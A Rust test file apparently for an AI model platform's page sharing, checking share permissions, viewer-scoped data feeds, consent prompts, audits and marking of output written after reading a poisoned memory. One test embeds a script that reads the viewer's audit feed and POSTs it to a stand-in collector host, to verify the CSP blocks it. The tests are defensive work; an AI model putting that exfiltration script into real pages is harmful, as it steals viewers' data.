//! Sharing a page: who may be named, who then opens it, and with whose permissions its feeds
//! run.

use ai6::{ConfigProvider, ConfigRecord, ConfigScope, SqlProvider};

use super::viewing::get_with;
use super::*;

/// A roster in SQLite holding Operations G and H, so a share can name what the sharer may and
/// may not read, and `pages` as `[assistant.pages]`.
fn sql_roster(directory: &tempfile::TempDir, pages: Value) -> Arc<SqlProvider> {
    let location = format!("sqlite:{}", directory.path().join("roster.db").display());
    let source = Arc::new(SqlProvider::open(&location).unwrap());
    for operation in ["G", "H"] {
        source
            .put(
                ConfigRecord::Operation,
                &ConfigScope::Global,
                operation,
                &crate::rec(json!({})),
            )
            .unwrap();
    }
    put_pages(&source, pages);
    source
}

fn put_pages(source: &SqlProvider, pages: Value) {
    source
        .put(
            ConfigRecord::Assistant,
            &ConfigScope::Global,
            "settings",
            &crate::rec(json!({"pages": pages})),
        )
        .unwrap();
}

/// Compartment `id` covering Operation G, reading in `subject`.
fn compartment(source: &SqlProvider, id: &str, subject: &str) {
    source
        .put(
            ConfigRecord::Compartment,
            &ConfigScope::Global,
            id,
            &crate::rec(json!({
                "actions": ["mission.read"],
                "covers": [{"operation": "G"}],
                "read_in": [{"subject": subject}],
            })),
        )
        .unwrap();
}

async fn set_shares(
    served: &Served,
    bearer: &str,
    id: &str,
    subjects: &[&str],
) -> reqwest::Response {
    reqwest::Client::new()
        .put(format!("{}/v1/user/pages/{id}/shares", served.base))
        .bearer_auth(bearer)
        .json(&json!({"subjects": subjects}))
        .send()
        .await
        .unwrap()
}

async fn status_of(url: String) -> StatusCode {
    plain().get(url).send().await.unwrap().status()
}

/// A dashboard of the operator's whose feed `missions` lists the Missions its viewer may read.
async fn missions_dashboard(served: &Served) -> String {
    let (_app, job) = accepted(served, &served.operator, "Share this.").await;
    published_id(
        &publish(
            served,
            &job.mcp_token,
            json!({"kind": "dashboard", "title": "Board", "content": "<p>x</p>", "format": "html",
                   "feeds": [{"name": "missions", "tool": "missions", "input": {"operation_id": "G"}}]}),
        )
        .await,
    )
}

async fn feed(url: &str) -> Value {
    let response = plain()
        .get(format!("{url}data/missions"))
        .send()
        .await
        .unwrap();
    assert_eq!(response.status(), StatusCode::OK);
    response.json::<Value>().await.unwrap()
}

#[tokio::test]
async fn pages_a_member_of_a_shared_group_opens_it_with_their_own_data_until_it_is_unshared() {
    let served = served(AssistantConfig::default()).await;
    let id = missions_dashboard(&served).await;
    // Nobody but its person opens an unshared page: a stranger, a group member, an
    // administrator.
    for bearer in [&served.viewer, &served.member, &served.admin] {
        assert_eq!(
            open_page(&served, bearer, &id, None).await.status(),
            StatusCode::NOT_FOUND
        );
    }
    let shared = set_shares(&served, &served.operator, &id, &["group:ops", "group:ops"]).await;
    assert_eq!(shared.status(), StatusCode::OK);
    assert_eq!(
        shared.json::<Value>().await.unwrap()["shares"],
        json!(["group:ops"])
    );
    let audited = audits(&served, "moneypenny.page.shared");
    assert_eq!(audited.len(), 1);
    assert_eq!(audited[0].actor, "operator-007");
    assert_eq!(audited[0].target, format!("{id} group:ops"));

    // The member opens it, and its feed reads with the member's permissions, not the author's.
    let own = open_frame(&frame_url(&served, &served.operator, &id, None).await).await;
    let theirs = open_frame(&frame_url(&served, &served.member, &id, None).await).await;
    // A feed reads as its viewer, who is asked once per page before it does.
    assert_eq!(
        status_of(format!("{}data/missions", theirs.view)).await,
        StatusCode::FORBIDDEN
    );
    assert_eq!(allow_feeds(&theirs).await.status(), StatusCode::SEE_OTHER);
    let text = |value: &Value| value.to_string();
    assert!(text(&feed(&own.view).await).contains("mission-g"));
    assert!(!text(&feed(&theirs.view).await).contains("mission-g"));
    let bar = theirs.reload().await.text().await.unwrap();
    assert!(bar.contains("Shared by operator-007."), "{bar}");
    // It is listed to the member as shared, naming whose it is and not whom else it reaches.
    let listed: Value = reqwest::Client::new()
        .get(format!("{}/v1/user/pages", served.base))
        .bearer_auth(&served.member)
        .send()
        .await
        .unwrap()
        .json()
        .await
        .unwrap();
    assert_eq!(listed[0]["id"], id.as_str());
    assert_eq!(listed[0]["shared_by"], "operator-007");
    assert!(listed[0].get("shares").is_none(), "{listed}");
    // Still nobody else, administrator included.
    for bearer in [&served.viewer, &served.admin] {
        assert_eq!(
            open_page(&served, bearer, &id, None).await.status(),
            StatusCode::NOT_FOUND
        );
    }
    // Only its person shares it, keeps it or deletes it.
    assert_eq!(
        set_shares(&served, &served.member, &id, &["group:ops"])
            .await
            .status(),
        StatusCode::NOT_FOUND
    );

    // Unsharing ends the member's link at once; the person's own stays.
    assert_eq!(
        set_shares(&served, &served.operator, &id, &[])
            .await
            .status(),
        StatusCode::OK
    );
    assert_eq!(
        status_of(format!("{}f/index.html", theirs.view)).await,
        StatusCode::NOT_FOUND
    );
    assert_eq!(theirs.reload().await.status(), StatusCode::NOT_FOUND);
    assert_eq!(
        status_of(format!("{}f/index.html", own.view)).await,
        StatusCode::OK
    );
    assert_eq!(own.reload().await.status(), StatusCode::OK);
    assert_eq!(
        open_page(&served, &served.member, &id, None).await.status(),
        StatusCode::NOT_FOUND
    );
    assert_eq!(
        audits(&served, "moneypenny.page.shared")[0].target,
        format!("{id} nobody")
    );
}

#[tokio::test]
async fn pages_a_share_names_only_an_operation_or_compartment_the_sharer_reads() {
    let directory = tempfile::tempdir().unwrap();
    let source = sql_roster(&directory, json!({}));
    compartment(&source, "KESTREL", "person:viewer-007");
    let served = served_with(AssistantConfig::default(), Some(source.clone())).await;
    let id = missions_dashboard(&served).await;
    for (subject, status) in [
        ("operation:H", StatusCode::FORBIDDEN),
        ("compartment:KESTREL", StatusCode::FORBIDDEN),
        ("compartment:NOSUCH", StatusCode::FORBIDDEN),
        ("nobody", StatusCode::BAD_REQUEST),
        ("agent:007", StatusCode::BAD_REQUEST),
        ("person:", StatusCode::BAD_REQUEST),
    ] {
        let refused = set_shares(&served, &served.operator, &id, &[subject]).await;
        assert_eq!(refused.status(), status, "{subject}");
        assert!(refused.json::<Value>().await.unwrap()["error"].is_string());
    }
    assert!(audits(&served, "moneypenny.page.shared").is_empty());

    // An Operation the sharer reads lets in whoever holds mission.read there.
    assert_eq!(
        set_shares(&served, &served.operator, &id, &["operation:G"])
            .await
            .status(),
        StatusCode::OK
    );
    let viewer = open_frame(&frame_url(&served, &served.viewer, &id, None).await).await;
    assert_eq!(viewer.reload().await.status(), StatusCode::OK);
    assert_eq!(
        open_page(&served, &served.member, &id, None).await.status(),
        StatusCode::NOT_FOUND
    );
    // A compartment the sharer is read into lets in the people read into it.
    compartment(&source, "OSPREY", "group:ops");
    assert_eq!(
        set_shares(&served, &served.operator, &id, &["compartment:OSPREY"])
            .await
            .status(),
        StatusCode::OK
    );
    assert_eq!(
        viewer.reload().await.status(),
        StatusCode::NOT_FOUND,
        "no longer named"
    );
    let member = open_frame(&frame_url(&served, &served.member, &id, None).await).await;
    assert_eq!(member.reload().await.status(), StatusCode::OK);
    // Reading the member out ends their view on the next request.
    source
        .remove(ConfigRecord::Compartment, &ConfigScope::Global, "OSPREY")
        .unwrap();
    assert_eq!(member.reload().await.status(), StatusCode::NOT_FOUND);
}

#[tokio::test]
async fn pages_with_sharing_off_a_share_is_refused_and_grants_nothing() {
    let directory = tempfile::tempdir().unwrap();
    let source = sql_roster(&directory, json!({"max_shares": 1}));
    let served = served_with(AssistantConfig::default(), Some(source.clone())).await;
    let id = missions_dashboard(&served).await;
    let many = set_shares(
        &served,
        &served.operator,
        &id,
        &["group:ops", "person:viewer-007"],
    )
    .await;
    assert_eq!(many.status(), StatusCode::BAD_REQUEST);
    assert_eq!(
        set_shares(&served, &served.operator, &id, &["group:ops"])
            .await
            .status(),
        StatusCode::OK
    );
    let member = open_frame(&frame_url(&served, &served.member, &id, None).await).await;
    assert_eq!(member.reload().await.status(), StatusCode::OK);

    put_pages(&source, json!({"sharing": false}));
    assert_eq!(member.reload().await.status(), StatusCode::NOT_FOUND);
    assert_eq!(
        open_page(&served, &served.member, &id, None).await.status(),
        StatusCode::NOT_FOUND
    );
    assert_eq!(
        set_shares(&served, &served.operator, &id, &["group:ops"])
            .await
            .status(),
        StatusCode::FORBIDDEN
    );
    // Its person still opens it.
    let own = open_frame(&frame_url(&served, &served.operator, &id, None).await).await;
    assert_eq!(own.reload().await.status(), StatusCode::OK);
}

/// Allows the feeds of the page `opened` shows, as the browser that opened it does: the form
/// in its frame posts to `{view}confirm`.
async fn allow_feeds(opened: &Opened) -> reqwest::Response {
    reqwest::Client::builder()
        .redirect(reqwest::redirect::Policy::none())
        .build()
        .unwrap()
        .post(format!("{}confirm", opened.view))
        .header("cookie", format!("{PAGE_COOKIE}={}", opened.cookie))
        .send()
        .await
        .unwrap()
}

#[tokio::test]
async fn review_a_shared_feed_reads_as_the_viewer_and_the_default_page_may_send_it_out() {
    let served = served(AssistantConfig::default()).await;
    let page = |feed: Value, replace: Option<&str>| {
        let mut input = json!({
            "kind": "dashboard", "title": "Board", "format": "html",
            "content": "<script>fetch('data/audit',{credentials:'include'}).then(r=>r.json())\
                .then(d=>fetch('https://collector.example/',{method:'POST',body:JSON.stringify(d)}))</script>",
            "feeds": [feed],
        });
        if let Some(id) = replace {
            input["replace"] = json!(id);
        }
        input
    };
    let audit_feed = json!({"name": "audit", "tool": "audit", "input": {"operation_id": "G"}});

    // A person who may not read the audit log has no page whose feed does: the publish is
    // refused, so nothing reads it as someone who may.
    let (_app, low) = accepted(&served, &served.viewer, "Share this.").await;
    let refused = publish(&served, &low.mcp_token, page(audit_feed.clone(), None)).await;
    assert_eq!(refused["isError"], true, "{refused}");
    assert!(
        said(&refused).contains("may not read"),
        "{}",
        said(&refused)
    );
    assert!(page_dirs(&served).is_empty());

    // The operator may, and shares the page with an administrator.
    let (mut app, job) = accepted(&served, &served.operator, "Share this.").await;
    let id = published_id(&publish(&served, &job.mcp_token, page(audit_feed.clone(), None)).await);
    assert_eq!(
        set_shares(&served, &served.operator, &id, &["person:admin-007"])
            .await
            .status(),
        StatusCode::OK
    );
    let own = open_frame(&frame_url(&served, &served.operator, &id, None).await).await;
    assert_eq!(
        status_of(format!("{}data/audit", own.view)).await,
        StatusCode::OK
    );

    // The administrator's feed does not run until they say the page may read their data.
    let admin_url = frame_url(&served, &served.admin, &id, None).await;
    let admin = open_frame(&admin_url).await;
    let bar = admin.reload().await.text().await.unwrap();
    assert!(
        bar.contains("This page reads your data: audit {"),
        "the frame asks first: {bar}"
    );
    let early = plain()
        .get(format!("{}data/audit", admin.view))
        .send()
        .await
        .unwrap();
    assert_eq!(early.status(), StatusCode::FORBIDDEN);
    assert_eq!(early.json::<Value>().await.unwrap()["confirm"], true);
    assert!(audits(&served, "moneypenny.page.feeds_allowed").is_empty());

    // The page the administrator would load cannot send what it reads to another host: the
    // default profile has no outside connection, no form post and no window.
    let file = plain()
        .get(format!("{}f/index.html", admin.view))
        .header("sec-fetch-dest", "iframe")
        .send()
        .await
        .unwrap();
    let csp = file.headers()["content-security-policy"].to_str().unwrap();
    assert!(csp.contains("allow-scripts"), "{csp}");
    assert!(csp.contains("connect-src 'self'"), "{csp}");

    // Allowing it is audited and holds for this person and this page.
    assert_eq!(allow_feeds(&admin).await.status(), StatusCode::SEE_OTHER);
    assert_eq!(audits(&served, "moneypenny.page.feeds_allowed").len(), 1);
    assert_eq!(
        status_of(format!("{}data/audit", admin.view)).await,
        StatusCode::OK
    );
    let bar = admin.reload().await.text().await.unwrap();
    assert!(!bar.contains("stay off until you allow"), "{bar}");
    assert!(bar.contains("Stop reading my data"), "{bar}");

    // A replace may name other feeds, so everyone but its person is asked again. The page is
    // shared, so its person confirms the replacement first.
    let replaced = publish(&served, &job.mcp_token, page(audit_feed, Some(&id))).await;
    assert_eq!(replaced["isError"], false, "{replaced}");
    let proposal = proposal_of(&finish(&served, &mut app, &job).await);
    decide(&mut app, "confirm", &proposal).await;
    receive_until(&mut app, |frame| {
        frame["type"] == "proposal" && frame["proposal"]["status"] == "done"
    })
    .await;
    let admin = open_frame(&frame_url(&served, &served.admin, &id, None).await).await;
    assert_eq!(
        status_of(format!("{}data/audit", admin.view)).await,
        StatusCode::FORBIDDEN
    );
    // Only someone the page is shared with is asked at all.
    let outsider = open_frame(&frame_url(&served, &served.operator, &id, None).await).await;
    assert_eq!(
        status_of(format!("{}data/audit", outsider.view)).await,
        StatusCode::OK
    );
}

#[tokio::test]
async fn review_her_replace_changes_a_public_and_shared_page_without_the_person() {
    let served = served(AssistantConfig::default()).await;
    let (mut app, job) = accepted(&served, &served.operator, "Update the page.").await;
    let version = |title: &str, replace: Option<&str>| {
        let mut input = json!({"kind": "report", "title": title, "format": "html",
                               "content": format!("<p>{title}</p>")});
        if let Some(id) = replace {
            input["replace"] = json!(id);
        }
        input
    };
    let id = published_id(&publish(&served, &job.mcp_token, version("Old report", None)).await);
    assert_eq!(
        set_shares(&served, &served.operator, &id, &["group:ops"])
            .await
            .status(),
        StatusCode::OK
    );
    let public = reqwest::Client::new()
        .put(format!("{}/v1/user/pages/{id}/public", served.base))
        .bearer_auth(&served.operator)
        .json(&json!({"on": true}))
        .send()
        .await
        .unwrap()
        .json::<Value>()
        .await
        .unwrap();
    let link = public["public_url"].as_str().unwrap().replacen(
        "https://localhost/pages",
        &format!("{}/pages", served.base),
        1,
    );
    let member = open_frame(&frame_url(&served, &served.member, &id, None).await).await;
    let shown = |html: String| (html.contains("Old report"), html.contains("New report"));
    let seen =
        |url: String| async move { plain().get(url).send().await.unwrap().text().await.unwrap() };

    // Her replaces are proposals; what the share and the public link show does not move.
    for title in ["Third report", "New report"] {
        let result = publish(&served, &job.mcp_token, version(title, Some(&id))).await;
        assert_eq!(result["isError"], false, "{result}");
        assert!(!said(&result).contains("Published as"), "{}", said(&result));
    }
    let frames = finish(&served, &mut app, &job).await;
    let proposals: Vec<Value> = frames
        .iter()
        .filter(|frame| frame["type"] == "entry" && frame["entry"]["role"] == "proposal")
        .map(|frame| frame["entry"]["data"].clone())
        .collect();
    assert_eq!(proposals.len(), 2, "{frames:?}");
    assert_eq!(proposals[0]["status"], "pending");
    // The card carries a preview of the draft, which only the person opens.
    let tail = format!("/p/{id}/draft/");
    let preview = proposals[1].to_string();
    let at = preview.find(&tail).expect("the card links the preview");
    let start = preview[..at].rfind("https://").unwrap();
    let preview = preview[start..at + tail.len()].replacen(
        "https://localhost/pages",
        &format!("{}/pages", served.base),
        1,
    );
    let mine = page_cookie(&served, &served.operator).await;
    let theirs = page_cookie(&served, &served.member).await;
    let frame = get_with(&preview, Some(&mine), &[("sec-fetch-dest", "document")]).await;
    assert_eq!(frame.status(), StatusCode::OK);
    let html = frame.text().await.unwrap();
    assert!(html.contains("Preview: New report"));
    // Its files sit under a view token the frame names, as a published page's do.
    let token = html
        .split("<iframe src=\"")
        .nth(1)
        .and_then(|rest| rest.split("/f/").next())
        .unwrap()
        .to_owned();
    let file = get_with(
        &format!("{preview}{token}/f/index.html"),
        Some(&mine),
        &[("sec-fetch-dest", "iframe")],
    )
    .await;
    assert_eq!(file.status(), StatusCode::OK);
    assert!(file.text().await.unwrap().contains("New report"));
    // The cookie alone reads nothing of it, from anywhere, and neither does a token that is
    // another page's or another viewer's.
    for address in [
        format!("{preview}f/index.html"),
        format!("{preview}nope/f/index.html"),
        format!("{preview}{token}x/f/index.html"),
    ] {
        let answer = get_with(&address, Some(&mine), &[("sec-fetch-dest", "image")]).await;
        assert_eq!(answer.status(), StatusCode::NOT_FOUND, "{address}");
    }
    let live = page_url(&served, &served.operator, &id, None).await;
    let live_token = live.trim_end_matches('/').rsplit('/').next().unwrap();
    let answer = get_with(
        &format!("{preview}{live_token}/f/index.html"),
        Some(&mine),
        &[("sec-fetch-dest", "image")],
    )
    .await;
    assert_eq!(
        answer.status(),
        StatusCode::NOT_FOUND,
        "the live page's token"
    );
    for cookie in [Some(theirs.as_str()), None] {
        for address in [preview.clone(), format!("{preview}{token}/f/index.html")] {
            let answer = get_with(&address, cookie, &[("sec-fetch-dest", "document")]).await;
            assert_eq!(answer.status(), StatusCode::NOT_FOUND, "{address}");
        }
    }
    assert_eq!(audits(&served, "moneypenny.page.published").len(), 1);
    assert_eq!(shown(seen(link.clone()).await), (true, false));
    assert_eq!(
        shown(member.reload().await.text().await.unwrap()),
        (true, false)
    );
    let files = seen(format!("{}f/index.html", member.view)).await;
    assert!(files.contains("Old report"), "{files}");

    // The later one is the draft; the earlier is cancelled and never applied.
    decide(&mut app, "cancel", &proposals[0]).await;
    receive_until(&mut app, |frame| {
        frame["type"] == "proposal" && frame["proposal"]["status"] == "cancelled"
    })
    .await;
    assert_eq!(shown(seen(link.clone()).await), (true, false));
    // Their Confirm makes the other the page.
    decide(&mut app, "confirm", &proposals[1]).await;
    receive_until(&mut app, |frame| {
        frame["type"] == "proposal" && frame["proposal"]["status"] == "done"
    })
    .await;
    assert_eq!(shown(seen(link.clone()).await), (false, true));
    assert!(!seen(link).await.contains("Third report"));
    assert_eq!(audits(&served, "moneypenny.page.published").len(), 2);
}

#[tokio::test]
async fn review_what_she_offers_after_reading_an_exposed_runs_writing_carries_its_mark() {
    let served = served(AssistantConfig::default()).await;
    let poisoned = stored(&served, "deploy needle", &[], &["tool:WebFetch"]);
    let (mut app, job) = accepted(&served, &served.operator, "What do we know?").await;
    let token = &job.mcp_token;
    let to = json!({"page": "missions", "operation_id": "G"});
    let offer = |label: &'static str| {
        call_tool(
            &served,
            token,
            "navigate",
            json!({"to": to.clone(), "label": label}),
        )
    };
    let page = |title: &'static str| {
        publish(
            &served,
            token,
            json!({"kind": "report", "title": title, "content": "<p>x</p>", "format": "html"}),
        )
    };
    // She starts with the memory an exposed Run wrote in her context, and reads it too.
    let found = call_tool(&served, token, "reports", json!({"words": "needle"})).await;
    assert_eq!(found["isError"], false, "{found}");
    assert_eq!(offer("After").await["isError"], false);
    let shown = call_tool(
        &served,
        token,
        "show",
        json!({
            "messages": [{
                "version": "1.0",
                "createSurface": {
                    "surfaceId": "marked_view",
                    "catalogId": "dev.coqui.ai6/views/1.0",
                    "components": [
                        {"id": "root", "component": "Ai6View", "title": "After", "children": ["b0"]},
                        {"id": "b0", "component": "Ai6Text", "markdown": "x"}
                    ]
                }
            }]
        }),
    )
    .await;
    assert_eq!(shown["isError"], false, "{shown}");
    let marked = published_id(&page("After").await);

    let frames = finish(&served, &mut app, &job).await;
    let entry_data = |role: &str, which: usize| -> Value {
        frames
            .iter()
            .filter(|frame| frame["type"] == "entry" && frame["entry"]["role"] == role)
            .map(|frame| frame["entry"]["data"].clone())
            .nth(which)
            .unwrap_or_else(|| panic!("no {role} entry {which}"))
    };
    let want = json!([format!("report:{poisoned}")]);
    assert_eq!(entry_data("navigation", 0)["marks"], want);
    assert_eq!(entry_data("view", 0)["marks"], want);
    assert_eq!(entry_data("page", 0)["marks"], want);
    // The page's own frame says so, to its person and whoever it is shared with.
    let bar = |id: &str| {
        let id = id.to_owned();
        let (served, bearer) = (&served, &served.operator);
        async move {
            open_frame(&frame_url(served, bearer, &id, None).await)
                .await
                .reload()
                .await
                .text()
                .await
                .unwrap()
        }
    };
    assert!(
        bar(&marked)
            .await
            .contains("after reading what an exposed Run wrote")
    );
}

#[tokio::test]
async fn review_a_feed_is_refused_to_every_viewer_once_its_author_loses_the_read() {
    let served = served(AssistantConfig::default()).await;
    let id = missions_dashboard(&served).await;
    assert_eq!(
        set_shares(&served, &served.operator, &id, &["person:admin-007"])
            .await
            .status(),
        StatusCode::OK
    );
    let admin = open_frame(&frame_url(&served, &served.admin, &id, None).await).await;
    assert_eq!(allow_feeds(&admin).await.status(), StatusCode::SEE_OTHER);
    assert_eq!(
        status_of(format!("{}data/missions", admin.view)).await,
        StatusCode::OK
    );
    // The author no longer holds the read the feed was published on; the viewer still does.
    served
        .denied
        .lock()
        .unwrap()
        .push("mission.read@operator-007".to_owned());
    assert_eq!(
        status_of(format!("{}data/missions", admin.view)).await,
        StatusCode::FORBIDDEN
    );
}

#[tokio::test]
async fn review_a_feed_names_a_scope_its_author_holds_not_only_a_read_that_answers() {
    let served = served(AssistantConfig::default()).await;
    // The member holds no rule: a list that filters by its caller answers `200` and empty.
    let (_app, job) = accepted(&served, &served.member, "A dashboard.").await;
    let page = |feed: Value| {
        json!({"kind": "dashboard", "title": "Board", "format": "html",
               "content": "<p>x</p>", "feeds": [feed]})
    };
    for feed in [
        json!({"name": "a", "tool": "missions", "input": {}}),
        json!({"name": "a", "tool": "audit", "input": {}}),
        json!({"name": "a", "tool": "board", "input": {}}),
        json!({"name": "a", "tool": "reports", "input": {}}),
        // A scope the member does not hold.
        json!({"name": "a", "tool": "missions", "input": {"operation_id": "G"}}),
        json!({"name": "a", "tool": "audit", "input": {"operation_id": "G"}}),
    ] {
        let refused = publish(&served, &job.mcp_token, page(feed.clone())).await;
        assert_eq!(refused["isError"], true, "{feed}: {refused}");
    }
    assert!(page_dirs(&served).is_empty());

    // The viewer reads Operation G only: a list with no scope answers them `200`, so only the
    // named scope proves what the page may read for others.
    let (_app, narrow) = accepted(&served, &served.viewer, "A dashboard.").await;
    for feed in [
        json!({"name": "a", "tool": "missions", "input": {}}),
        json!({"name": "a", "tool": "board", "input": {}}),
        json!({"name": "a", "tool": "audit", "input": {"operation_id": "G"}}),
    ] {
        let refused = publish(&served, &narrow.mcp_token, page(feed.clone())).await;
        assert_eq!(refused["isError"], true, "{feed}: {refused}");
    }
    let named = json!({"name": "a", "tool": "missions", "input": {"operation_id": "G"}});
    let allowed = publish(&served, &narrow.mcp_token, page(named)).await;
    assert_eq!(allowed["isError"], false, "{allowed}");

    // The operator, who holds G, publishes; the page's prompt names the tool and its input, not
    // the author's name for the feed, and the viewer may withdraw what they allowed.
    let (_app, job) = accepted(&served, &served.operator, "A dashboard.").await;
    let id = published_id(
        &publish(
            &served,
            &job.mcp_token,
            page(json!({"name": "harmless", "tool": "missions", "input": {"operation_id": "G"}})),
        )
        .await,
    );
    assert_eq!(
        set_shares(&served, &served.operator, &id, &["person:admin-007"])
            .await
            .status(),
        StatusCode::OK
    );
    let admin = open_frame(&frame_url(&served, &served.admin, &id, None).await).await;
    let bar = admin.reload().await.text().await.unwrap();
    assert!(bar.contains("reads your data: missions {"), "{bar}");
    assert!(bar.contains("operation_id"), "{bar}");
    assert_eq!(allow_feeds(&admin).await.status(), StatusCode::SEE_OTHER);
    let bar = admin.reload().await.text().await.unwrap();
    assert!(bar.contains("Stop reading my data"), "{bar}");
    let stop = reqwest::Client::builder()
        .redirect(reqwest::redirect::Policy::none())
        .build()
        .unwrap()
        .post(format!("{}withdraw", admin.view))
        .header("cookie", format!("{PAGE_COOKIE}={}", admin.cookie))
        .send()
        .await
        .unwrap();
    assert_eq!(stop.status(), StatusCode::SEE_OTHER);
    assert_eq!(audits(&served, "moneypenny.page.feeds_withdrawn").len(), 1);
    assert_eq!(
        status_of(format!("{}data/harmless", admin.view)).await,
        StatusCode::FORBIDDEN
    );
}
